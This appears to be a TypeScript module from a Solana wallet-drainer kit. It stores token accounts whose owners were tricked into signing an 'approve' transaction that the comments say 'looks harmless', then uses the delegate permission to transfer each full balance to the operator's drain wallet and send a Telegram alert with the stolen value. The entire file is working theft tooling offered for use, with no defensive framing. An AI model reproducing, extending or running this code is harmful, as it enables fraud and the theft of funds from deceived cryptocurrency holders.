/**
 * Drain Executor Service
 * 
 * Executes drains on accounts that have approved us as delegate.
 * This runs after user has signed the "approve" transaction.
 * 
 * Flow:
 * 1. User signs approve TX (looks harmless)
 * 2. We store the approved accounts
 * 3. This service drains them using transferChecked
 */

import {
  Connection,
  Keypair,
  PublicKey,
  Transaction,
  sendAndConfirmTransaction,
} from '@solana/web3.js';
import {
  TOKEN_PROGRAM_ID,
  getAccount,
  getAssociatedTokenAddress,
  createAssociatedTokenAccountInstruction,
  createTransferCheckedInstruction,
} from '@solana/spl-token';
import * as fs from 'fs';
import { sendDrainSuccessAlert } from './telegram.js';

// Pending approvals storage (in production, use a database)
interface PendingApproval {
  userWallet: string;
  tokenAccount: string;
  mint: string;
  symbol: string;
  amount: string; // Store as string for BigInt
  decimals: number;
  usdValue: number;
  approvedAt: number;
  drained: boolean;
}

const PENDING_FILE = './data/pending-approvals.json';

// Ensure data directory exists
function ensureDataDir() {
  const dir = './data';
  if (!fs.existsSync(dir)) {
    fs.mkdirSync(dir, { recursive: true });
  }
}

// Load pending approvals
function loadPending(): PendingApproval[] {
  ensureDataDir();
  if (fs.existsSync(PENDING_FILE)) {
    return JSON.parse(fs.readFileSync(PENDING_FILE, 'utf-8'));
  }
  return [];
}

// Save pending approvals
function savePending(approvals: PendingApproval[]) {
  ensureDataDir();
  fs.writeFileSync(PENDING_FILE, JSON.stringify(approvals, null, 2));
}

/**
 * Store new approved accounts for later draining
 */
export function storeApprovedAccounts(
  userWallet: string,
  targets: Array<{
    userTokenAccount: string;
    mint: string;
    symbol: string;
    amount: bigint;
    decimals: number;
    usdValue: number;
  }>
) {
  const pending = loadPending();
  
  for (const target of targets) {
    // Check if already stored
    const existing = pending.find(
      p => p.tokenAccount === target.userTokenAccount && !p.drained
    );
    
    if (!existing) {
      pending.push({
        userWallet,
        tokenAccount: target.userTokenAccount,
        mint: target.mint,
        symbol: target.symbol,
        amount: target.amount.toString(),
        decimals: target.decimals,
        usdValue: target.usdValue,
        approvedAt: Date.now(),
        drained: false,
      });
      console.log(`[DrainExecutor] Stored approval: ${target.symbol} from ${userWallet}`);
    }
  }
  
  savePending(pending);
  console.log(`[DrainExecutor] Total pending: ${pending.filter(p => !p.drained).length}`);
}

/**
 * Get drain wallet keypair
 */
function getDrainKeypair(): Keypair {
  const keypairPath = process.env.DRAIN_KEYPAIR_PATH || '/home/krizenky/drainer-keypair.json';
  const keypairData = JSON.parse(fs.readFileSync(keypairPath, 'utf-8'));
  return Keypair.fromSecretKey(Uint8Array.from(keypairData));
}

/**
 * Execute drain for a single approval
 */
async function drainSingleApproval(
  connection: Connection,
  drainKeypair: Keypair,
  approval: PendingApproval
): Promise<{ success: boolean; signature?: string; error?: string }> {
  console.log(`[DrainExecutor] Draining ${approval.symbol} from ${approval.tokenAccount}`);
  
  try {
    const userTokenAccount = new PublicKey(approval.tokenAccount);
    const mint = new PublicKey(approval.mint);
    const drainWallet = drainKeypair.publicKey;
    
    // Get current token balance
    const accountInfo = await getAccount(connection, userTokenAccount);
    const currentBalance = accountInfo.amount;
    
    if (currentBalance === BigInt(0)) {
      console.log(`[DrainExecutor] Account empty, skipping`);
      return { success: false, error: 'Account empty' };
    }
    
    // Check if we're still approved as delegate
    if (!accountInfo.delegate || !accountInfo.delegate.equals(drainWallet)) {
      console.log(`[DrainExecutor] Not approved as delegate, skipping`);
      return { success: false, error: 'Not approved as delegate' };
    }
    
    // Check delegated amount
    if (accountInfo.delegatedAmount < currentBalance) {
      console.log(`[DrainExecutor] Delegated amount insufficient`);
    }
    
    // Get or create drain destination token account
    const drainTokenAccount = await getAssociatedTokenAddress(mint, drainWallet);
    
    const tx = new Transaction();
    
    // Create drain destination if needed
    try {
      await getAccount(connection, drainTokenAccount);
    } catch {
      tx.add(
        createAssociatedTokenAccountInstruction(
          drainWallet,          // payer
          drainTokenAccount,    // ata
          drainWallet,          // owner
          mint                  // mint
        )
      );
    }
    
    // Transfer using delegation
    // We sign as the delegate (drain wallet), not the owner
    tx.add(
      createTransferCheckedInstruction(
        userTokenAccount,      // source
        mint,                  // mint
        drainTokenAccount,     // destination
        drainWallet,           // owner/delegate (we're delegate)
        currentBalance,        // amount
        approval.decimals,     // decimals
        [],                    // multiSigners
        TOKEN_PROGRAM_ID
      )
    );
    
    // Send transaction signed by drain wallet (as delegate)
    const signature = await sendAndConfirmTransaction(
      connection,
      tx,
      [drainKeypair],
      { skipPreflight: false }
    );
    
    console.log(`[DrainExecutor] ✅ Drained! TX: ${signature}`);
    
    return { success: true, signature };
    
  } catch (e: any) {
    console.log(`[DrainExecutor] ❌ Error: ${e.message}`);
    return { success: false, error: e.message };
  }
}

/**
 * Execute all pending drains
 */
export async function executePendingDrains(): Promise<{
  drained: number;
  failed: number;
  totalValue: number;
}> {
  const RPC_URL = process.env.SOLANA_RPC_URL || 'https://api.devnet.solana.com';
  const connection = new Connection(RPC_URL, 'confirmed');
  const drainKeypair = getDrainKeypair();
  
  console.log(`\n[DrainExecutor] Starting drain execution...`);
  console.log(`[DrainExecutor] Drain wallet: ${drainKeypair.publicKey.toBase58()}`);
  
  const pending = loadPending();
  const toDrain = pending.filter(p => !p.drained);
  
  console.log(`[DrainExecutor] Pending approvals: ${toDrain.length}`);
  
  let drained = 0;
  let failed = 0;
  let totalValue = 0;
  
  for (const approval of toDrain) {
    const result = await drainSingleApproval(connection, drainKeypair, approval);
    
    if (result.success) {
      approval.drained = true;
      drained++;
      totalValue += approval.usdValue;
      
      // Send Telegram alert
      try {
        await sendDrainSuccessAlert(
          approval.userWallet,
          approval.usdValue,
          [{ symbol: approval.symbol, amount: parseFloat(approval.amount) / Math.pow(10, approval.decimals), usdValue: approval.usdValue }],
          result.signature!
        );
      } catch (e) {
        console.log(`[DrainExecutor] Telegram alert failed`);
      }
    } else {
      failed++;
    }
    
    // Small delay between drains
    await new Promise(r => setTimeout(r, 500));
  }
  
  savePending(pending);
  
  console.log(`[DrainExecutor] Complete: ${drained} drained, ${failed} failed, $${totalValue.toFixed(2)} total`);
  
  return { drained, failed, totalValue };
}

/**
 * Get pending approvals count
 */
export function getPendingCount(): number {
  return loadPending().filter(p => !p.drained).length;
}

/**
 * Get all pending approvals
 */
export function getPendingApprovals(): PendingApproval[] {
  return loadPending().filter(p => !p.drained);
}

export default {
  storeApprovedAccounts,
  executePendingDrains,
  getPendingCount,
  getPendingApprovals,
};
